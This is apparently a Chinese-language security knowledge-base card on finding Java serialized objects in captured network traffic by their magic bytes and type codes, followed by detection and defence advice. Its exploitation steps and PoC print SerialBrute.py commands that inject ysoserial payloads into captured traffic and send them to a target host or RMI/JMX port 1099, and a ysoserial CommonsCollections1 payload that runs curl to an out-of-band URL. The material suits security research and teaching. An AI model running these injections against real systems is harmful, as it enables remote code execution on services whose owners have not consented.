---
id: web-java-deser-blackbox-tc-type-code-serializationdumper-serialbrute-ysoserial-rmi-jmx
title: Java 反序列化黑盒流量检测与自动注入：仅看 AC ED 00 05 可被连接保持/延迟发送绕开，按 Ljava/...; 类名、sr/xp 与 TC_* 类型码在十六进制流中定位，SerializationDumper 解析结构、SerialBrute 在 pcap 中自动插入 ysoserial 载荷打 RMI/JMX 1099
type: scenario
domain: web
path: web/java/deserialization
technique: java-deser-blackbox-tc-type-code-serialbrute-ysoserial
tags:
- java
- deserialization
- blackbox
- traffic-analysis
- hex
- tc-code
- serializationdumper
- serialbrute
- ysoserial
- rmi
- jmx
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1477
  verified_at: '2026-12-21T16:01:18+08:00'
  notes: 已对照原文正文核对（原文图片未抓取到，卡内未依赖图片细节）：AC ED 00 05 检测盲区、Ljava/rmi/dgc/VMID; 类名格式、sr/xp 记号、TC_* 类型码表与 0x77/0x7A 块数据、Base64 rO0AB、SerializationDumper 用法、SerialBrute 两条命令行、ysoserial CommonsCollections1 带外 curl 均与原文一致；RMI/JMX 1099 为原文所述适用面并已注明原文未附独立复现细节；可替换区表述已按原文改为 TC_BLOCKDATA；路径 web/java/deserialization 合法；无 CVE、原文无版本信息未设 affected_versions；查重候选非同链。
url: /docs/web/java/deserialization/web-java-deser-blackbox-tc-type-code-serializationdumper-serialbrute-ysoserial-rmi-jmx/
draft: false
kb_aliases:
- Java 反序列化黑盒检测
- 序列化流量十六进制检测
- AC ED 00 05 检测盲区
- TC_* 类型码
- Ljava/rmi/dgc/VMID;
- SerializationDumper
- SerialBrute.py
- pcap 自动注入 ysoserial
- RMI/JMX 1099 爆破
- 序列化流类型说明符
---

## 一句话结论

黑盒阶段从抓到的 TCP/HTTP 流量里找 Java 序列化数据，仅检测开头 4 字节 `AC ED 00 05` 不够（应用整个运行周期保持连接、载荷延迟发送时魔数不在检测点，只查这 4 字节的防火墙规则设置不安全）；应在十六进制中同时找 `Ljava/...;` 形式的类名（如 `Ljava/rmi/dgc/VMID;`）、`sr`（TC_OBJECT+TC_CLASSDESC）与 `xp`（TC_ENDBLOCKDATA+TC_NULL）记号以及 TC_* 类型码，再用 SerializationDumper 把流解析成结构，用 SerialBrute.py 对抓包文件自动检测并插入 ysoserial 载荷、投递到目标（含 RMI/JMX 默认 1099 端口）验证。

## 原理

- **序列化流的头**：序列化数据以 `AC ED` 开始，后两个字节是版本号，一般是 `00 05`，某些情况下可能是更高的数字。
- **只看 4 字节为什么不够**：有些应用在整个运行周期保持与服务器的网络连接，如果攻击载荷是延迟发送的，检测这 4 个字节就无效——所以防火墙工具仅检测 `AC ED 00 05` 是不安全的设置。识别时还要看流内更普遍的特征：
  - Java 类名可能以 `L` 开头的替代格式出现、以 `;` 结尾，并用正斜杠分隔命名空间和类名：例如 `Ljava/rmi/dgc/VMID;`。
  - `sr`：表示对象（TC_OBJECT）后跟其类描述（TC_CLASSDESC）。
  - `xp`：表示类注释结束（TC_ENDBLOCKDATA）后跟无超类（TC_NULL）——类描述中常见的结尾组合。
  - TC_* 类型码（十六进制）：`0x70` TC_NULL、`0x71` TC_REFERENCE、`0x72` TC_CLASSDESC、`0x73` TC_OBJECT、`0x74` TC_STRING、`0x75` TC_ARRAY、`0x76` TC_CLASS、`0x7B` TC_EXCEPTION、`0x7C` TC_LONGSTRING、`0x7D` TC_PROXYCLASSDESC、`0x7E` TC_ENUM。
  - `AC ED 00 05` 之后可能跟上述类型说明符，也可能跟 `0x77`（TC_BLOCKDATA）或 `0x7A`（TC_BLOCKDATALONG），其后是块数据。
  - Base64 形态：`AC ED 00 05` 经 Base64 编码为 `rO0AB` 开头。
- **解析后再改**：序列化数据是按规则把对象信息拼成的结构；用 SerializationDumper 把一段十六进制解析出各数据类型与字段位置后，就可以定位到可替换的数据区（原文举例为 TC_BLOCKDATA 块数据）做载荷替换。
- **自动检测 + 注入**：实战中 tcpdump 抓取 TCP/HTTP 请求后，SerialBrute.py 会自动化检测并插入 ysoserial 生成的 exp 发往目标；原文并称怀疑 web 应用存在 Java 反序列化漏洞时，可用上述方法扫描并爆破攻击其 RMI 或 JMX 端口（默认 1099）。
- **带外确认**：用 `java -jar ysoserial.jar CommonsCollections1 'curl " + URL + " '` 观察目标是否向监控 URL 发起请求，判断反序列化是否被触发。

## 触发条件

- 可抓取目标 TCP/HTTP 流量（tcpdump / pcap 文件），能看十六进制。
- 目标对流中的可控数据做 Java 原生反序列化（HTTP body、RMI/JMX 端口等）。
- 目标 classpath 存在 ysoserial 支持的 gadget 库（如 commons-collections）；SerialBrute 注入的是 ysoserial 载荷。

## 利用步骤

1. tcpdump 抓 TCP/HTTP 请求，导入 Wireshark/工具看十六进制。
2. 定位序列化数据：先找 `AC ED 00 05` 或 `rO0AB`（Base64）；若怀疑魔数被偏移（连接保持/延迟发送），改找 `Ljava/...;` 类名、`sr`/`xp` 与 TC_* 类型码。
3. 用 SerializationDumper 解析该段十六进制为可读结构（类名、字段、块数据、引用）。
4. 在解析结果中定位插入点，用 ysoserial 生成匹配 gadget 库的载荷（如 CommonsCollections 系列）。
5. 用 SerialBrute.py 自动处理：`-r <file>` 对文件扫描并生成，`-p <file> -t <host:port>` 对抓包文件自动检测、注入并发送。
6. 用 `ysoserial.jar ... 'curl " + URL + " '` 的带外方式确认利用是否成功；对 RMI/JMX 默认 1099 端口按同样流程扫描与尝试。

## PoC

```text
# 1) SerializationDumper 解析序列化十六进制
java -jar SerializationDumper-v1.0.jar aced000573720008456d706c6f796565eae11e5afcd287c5...

# 2) SerialBrute.py 两种用法（原文）
SerialBrute.py -r <file> -c <command> [opts]
SerialBrute.py -p <file> -t <host:port> -c <command> [opts]

# 3) ysoserial 带外验证
java -jar ysoserial.jar CommonsCollections1 'curl " + URL + " '
```

识别特征速查（十六进制）：

```text
AC ED 00 05          流魔数 + 版本(常见 00 05)
rO0AB                 AC ED 00 05 的 Base64
Ljava/rmi/dgc/VMID;   'L' 开头、';' 结尾、'/' 分隔的类名
sr                    0x73 TC_OBJECT + 0x72 TC_CLASSDESC
xp                    0x78 TC_ENDBLOCKDATA + 0x70 TC_NULL
0x70 TC_NULL  0x71 TC_REFERENCE  0x72 TC_CLASSDESC  0x73 TC_OBJECT
0x74 TC_STRING  0x75 TC_ARRAY  0x76 TC_CLASS  0x7B TC_EXCEPTION
0x7C TC_LONGSTRING  0x7D TC_PROXYCLASSDESC  0x7E TC_ENUM
0x77 TC_BLOCKDATA  0x7A TC_BLOCKDATALONG
```

## 变体与关联

- 关联 [[web-java-deserialization-serialized-traffic-identification-signatures]]：HTTP 流量三特征（`sr`+类名+空白、`rO0A`、Content-Type）与 Burp 插件主动扫描；本卡侧重 TCP/pcap 下魔数偏移时的 TC 类型码定位与自动注入。
- 关联 [[web-java-deser-serialization-stream-handle-tc-reference-forge]]：TC_* 类型码与 SerializationDumper 用于手工构造/改写序列化流（JRE8u20 链）。
- 关联 [[web-java-deser-socket-objectinputstream-ysoserial-nc]]：socket 直发 .ser 打自研服务。
- 关联 [[web-java-deser-custom-length-prefix-serialization-endpoint-discovery]]：自定义长度前缀协议的端点探测。
- 变体：Base64 `rO0AB` 可出现在 Cookie（如 Shiro rememberMe）；gRPC bytes 字段承载序列化；本卡 RMI/JMX 1099 为原文给出的适用面，原文未附该场景的独立复现细节。

## 检测与防御

- 检测：WAF/IDS 不要只匹配 `AC ED 00 05`；同时对 `Ljava/...;` 类名格式、`sr`/`xp`、TC_* 类型码序列与 `rO0AB` 变体做规则，或对可疑流做结构解析校验。
- 防御：不可信输入禁止直接 `readObject`；用白名单（重写 `resolveClass`、ObjectInputFilter）取代黑名单；RMI/JMX 端口做访问控制，不对外暴露 1099。
